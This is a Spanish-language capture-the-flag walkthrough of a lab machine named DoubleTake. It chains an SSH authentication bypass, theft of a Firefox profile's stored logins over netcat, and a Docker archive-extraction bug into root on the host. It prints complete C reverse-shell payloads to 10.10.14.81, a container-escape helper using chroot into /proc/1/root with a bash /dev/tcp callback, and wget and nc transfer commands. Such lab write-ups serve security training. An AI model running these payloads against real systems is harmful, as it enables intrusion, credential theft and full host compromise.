# DoubleTake

**Dificultad:** Media

### Reconocimiento

#### 1. Descubrimiento de puertos y servicios

**1.1. Escaneo de servicios y versiones**

```bash
nmap -sVC -p22,80 -oN nmap/targeted <TARGET_IP>
```

**Puertos abiertos encontrados:**

| Puerto | Servicio | Versión / Detalle       |
| ------ | -------- | ----------------------- |
| 22/tcp | SSH      | OpenSSH 10.6            |
| 80/tcp | HTTP     | nginx 1.24.0 (Ubuntu)   |

**Resultados clave:**

* **22/tcp** → `OpenSSH 10.6` (protocolo 2.0)
* **80/tcp** → `nginx 1.24.0 (Ubuntu)`; devuelve `401 Unauthorized` con `Basic realm="Zentara"`

***

#### 2. Enumeración web — Puerto 80

**2.1. Escaneo de scripts HTTP**

```bash
nmap -p80 --script http-enum,http-headers,http-methods,http-title,http-robots.txt -oN nmap/webScan <TARGET_IP>
```

**2.2. Comprobación manual de cabeceras**

```bash
curl -i http://<TARGET_IP>/
```

**Hallazgos relevantes:**

* Cabecera `WWW-Authenticate: Basic realm="Zentara"` con respuesta `401 Unauthorized`
* Métodos permitidos: `GET`, `OPTIONS`, `HEAD`
* No aparecen rutas públicas ni endpoints accesibles sin autenticación

***

#### 3. Análisis de versiones (vector inicial)

Al no haber superficie web expuesta sin credenciales, revisamos la versión de SSH detectada (`OpenSSH 10.6`).

* **Vector identificado:** **CVE-2026-123158** (*SSHole*, CVSS 3.1: `8.1`), un fallo de omisión de autenticación por contraseña en OpenSSH `< 10.6p2` bajo entornos Linux con `musl libc` y sin PAM (como Alpine Linux).
* **Comportamiento del fallo:** una secuencia específica de intentos de autenticación (primero una contraseña incorrecta seguida de una cadena larga, de 300 caracteres `A` por defecto) provoca que el servidor acepte el acceso para un usuario existente sin conocer su contraseña.

***

### Explotación

#### 1. Acceso inicial como `alpine` (CVE-2026-123158)

Probamos usuarios habituales mediante el PoC local `exploits/Attack-CVE-2026-123158.py` y obtenemos acceso como `alpine`:

```bash
python3 exploits/Attack-CVE-2026-123158.py <TARGET_IP> 22 alpine
ssh alpine@<TARGET_IP>
```

**1.1. Verificación del entorno**

```bash
id
uname -a
cat /etc/passwd
which xz
ls -la /usr/bin/xz
```

**Pista clave:** el sistema corresponde a un contenedor **Alpine Linux** (entorno reducido basado en `musl libc`), no al host Ubuntu que exponía el puerto 80. El servicio SSH de entrada vive dentro de este contenedor aislado.

***

#### 2. Enumeración interna y extracción del perfil de Firefox

Al enumerar el contenedor sin encontrar vías directas de escalada local, localizamos un perfil de Mozilla Firefox (`zentara.default`) que contiene:

* `logins.json`
* `key4.db`
* `cert9.db`
* `pkcs11.txt`
* `prefs.js`

**2.1. Transferencia del perfil hacia nuestra máquina (`content/`)**

```bash
# En nuestra máquina (repetir o empaquetar según cada fichero)
nc -lvnp 4444 > logins.json

# Desde la sesión en el contenedor
nc <ATTACKER_IP> 4444 < logins.json
nc <ATTACKER_IP> 4444 < key4.db
```

***

#### 3. Recuperación de credenciales de `bob`

Al inspeccionar `logins.json`, observamos la siguiente entrada asociada a la pasarela interna de Docker (`172.17.0.1`):

```json
{
  "hostname": "http://172.17.0.1",
  "httpRealm": "Zentara",
  "encryptedUsername": "Ym9i",
  "encryptedPassword": "Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==",
  "encType": 0
}
```

**Pista clave:** el campo `"encType": 0` indica que los valores no están cifrados con NSS, sino únicamente codificados en Base64. Por eso al ejecutar `firepwd.py` sobre el perfil la herramienta valida `password check? True`, pero no muestra credenciales descifrables.

**3.1. Decodificación desde terminal**

```bash
echo 'Ym9i' | base64 -d
echo 'Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==' | base64 -d

# Verificación opcional del perfil NSS
python firepwd.py -d content/zentara.default
```

**Credenciales obtenidas:**

| Usuario | Contraseña                  | Ámbito de uso                            |
| ------- | --------------------------- | ---------------------------------------- |
| `bob`   | `CorrectHorseBatteryStaple` | SSH (contenedor) y Basic Auth (`Zentara`) |

***

#### 4. Acceso como `bob` y lectura de `user.txt`

Probamos las credenciales recuperadas por SSH:

```bash
ssh bob@<TARGET_IP>
```

Una vez dentro de la sesión de `bob`, verificamos su directorio personal y la flag de usuario:

```bash
ls -la ~
# -rw-r-----    1 root     bob             33 Dec  9 16:53 user.txt
cat ~/user.txt
```

***

#### 5. Acceso a la aplicación web Zentara (puerto 80)

Con `bob:CorrectHorseBatteryStaple` superamos la autenticación básica de `http://<TARGET_IP>/`:

* La aplicación muestra una interfaz web (*Zentara*) con información de contenedores que revela la versión **Docker Engine 29.5.0**.
* Incluye un endpoint de despliegue **`POST /deploy`** que acepta archivos comprimidos (`archive`), una ruta de destino (`workspace`) y el nombre del contenedor (`container=zentara-alpine`).
* Internamente, `/deploy` reenvía el archivo recibido al demonio de Docker del host mediante `PUT /containers/{id}/archive`, extrayendo el contenido en la ruta indicada del contenedor con permisos de `root`.

***

### Escalada de privilegios

#### 1. Caminos descartados y análisis de CVE-2026-41567

**1.1. Enumeración local en el contenedor**

```bash
ps aux
id
sudo -l
```

* **Pista:** el entorno Alpine es muy reducido (sin `sudo`/`su` utilizables ni procesos periódicos vulnerables a simple vista), por lo que la vía principal está en la interacción entre `/deploy` y el demonio Docker del host.

**1.2. Vulnerabilidad de Docker Engine (`CVE-2026-41567`)**

Docker Engine **29.5.0** es vulnerable a **CVE-2026-41567** (*Docker Engine < 29.5.1 Arbitrary Code Execution*):

* Cuando el demonio procesa un archivo comprimido enviado mediante `PUT /containers/{id}/archive` (o `docker cp -`), un fallo en el orden de operaciones hace que resuelva binarios de descompresión (como `xz` o `unpigz`) **desde el sistema de archivos del contenedor** en lugar del host.
* Como el demonio de Docker corre como `root` en el host, ejecutar un `/usr/bin/xz` manipulado dentro del contenedor deriva en ejecución de código con privilegios de `root` en el host.

***

#### 2. Flujo de explotación en dos pasos

La explotación se divide en dos peticiones a `POST /deploy`: primero depositamos el binario sin activar ningún descompresor, y después forzamos su ejecución enviando un `.tar.xz`.

**2.1. Paso A — Depositar `/usr/bin/xz` sin ejecutarlo**

> **Nota práctica (compilación en Alpine):** el contenedor usa `musl libc` en lugar de `glibc`. Cualquier binario compilado en nuestra máquina debe compilarse de forma estática (`gcc -static`) —por ejemplo a partir de `exploits/xz.c`— o sustituirse por un script con shebang `#!/bin/sh` para evitar errores de enlazado dinámico.

**Código (`exploits/xz.c`):**

```c
#include <stdio.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>
#include <netinet/in.h>
#include <arpa/inet.h>

int main(void){
    int port = 334;
    struct sockaddr_in revsockaddr;

    int sockt = socket(AF_INET, SOCK_STREAM, 0);
    revsockaddr.sin_family = AF_INET;       
    revsockaddr.sin_port = htons(port);
    revsockaddr.sin_addr.s_addr = inet_addr("10.10.14.81");

    connect(sockt, (struct sockaddr *) &revsockaddr, 
    sizeof(revsockaddr));
    dup2(sockt, 0);
    dup2(sockt, 1);
    dup2(sockt, 2);

    char * const argv[] = {"/bin/sh", NULL};
    execve("/bin/sh", argv, NULL);

    return 0;       
}
```

Empaquetamos el binario en un archivo `.tar` **sin compresión** respetando la ruta `/usr/bin/xz` y lo subimos con `workspace=/`:

```bash
mkdir -p pkg/usr/bin
cp exploits/xz pkg/usr/bin/xz
cd pkg && tar cf ../plant.tar usr/bin/xz && cd ..

curl -u 'bob:CorrectHorseBatteryStaple' \
  -F 'archive=@plant.tar' \
  -F 'workspace=/' \
  -F 'container=zentara-alpine' \
  http://<TARGET_IP>/deploy
```

* **Por qué funciona:** al tratarse de un `.tar` sin compresión, el demonio solo extrae el contenido y sobrescribe `/usr/bin/xz` dentro de `zentara-alpine`, sin invocar todavía ningún descompresor.

**2.2. Paso B — Disparar la descompresión**

Preparamos un listener en el puerto configurado en `exploits/xz.c` (`334`), generamos un `.tar.xz` mínimo y lo enviamos al mismo endpoint:

```bash
# Listener en la máquina atacante
nc -lvnp 334

# Generar y subir el archivo disparador
echo x > t && tar cf - t | xz > trigger.tar.xz
curl -u 'bob:CorrectHorseBatteryStaple' \
  -F 'archive=@trigger.tar.xz' \
  -F 'workspace=/' \
  -F 'container=zentara-alpine' \
  http://<TARGET_IP>/deploy
```

Al intentar descomprimir `trigger.tar.xz`, el demonio Docker localiza y ejecuta nuestro `/usr/bin/xz` como `root`.

***

#### 3. Salto del namespace del contenedor al host (`doubletake`)

**3.1. Comprobación del contexto inicial**

```bash
whoami
uname -a
cat /root/root.txt
```

> **Gotcha observado:** aunque `whoami` devuelve `root` y `uname -a` muestra el kernel del host (`Linux doubletake ...`), el sistema de archivos raíz sigue correspondiendo al del contenedor (por lo que `cat /root/root.txt` falla con `No such file or directory`).

**3.2. Escape definitivo al filesystem del host (`exploits/host.c`)**

Para escapar del *mount namespace* del contenedor al sistema de archivos real del host, utilizamos el helper `exploits/host.c` compilado estáticamente:

1. Monta `procfs` (`mount("proc", "/proc", "proc", 0, NULL)`).
2. Cambia la raíz al namespace del proceso `1` del host (`chroot("/proc/1/root")` seguido de `chdir("/")`).
3. Lanza una nueva conexión inversa hacia nuestra máquina en el puerto `4334`.

> **Nota práctica:** montar `proc` antes del `chroot("/proc/1/root")` es imprescindible; sin este paso previo, la ruta puede no exponer el árbol del host y la nueva sesión permanecería atrapada en el contenedor.

**Código (`exploits/host.c`):**

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h> // Necesario para mount()

int main(void) {
    mount("proc", "/proc", "proc", 0, NULL);

    chroot("/proc/1/root");
    chdir("/");

    execl("/bin/bash", "bash", "-c", "bash -i >& /dev/tcp/10.10.14.81/4334 0>&1", NULL);
    return 1;
}
```

**3.3. Compilación, transferencia y ejecución**

```bash
# En nuestra máquina
gcc -static -o exploits/host exploits/host.c
python3 -m http.server 8000
nc -lvnp 4334

# En la shell privilegiada obtenida en el paso 2.2
cd /tmp
wget http://<ATTACKER_IP>:8000/host
chmod u+x host
./host
```

***

#### 4. Verificación en el host y flag final

En la nueva sesión recibida en el puerto `4334` confirmamos que ya estamos en el host Ubuntu (`doubletake`):

```bash
uname -a
# Linux doubletake 6.8.0-149-generic #149-Ubuntu SMP PREEMPT_DYNAMIC Fri Oct 23 13:21:10 UTC 2026 x86_64 x86_64 x86_64 GNU/Linux
hostname
# doubletake
cat /root/root.txt
```
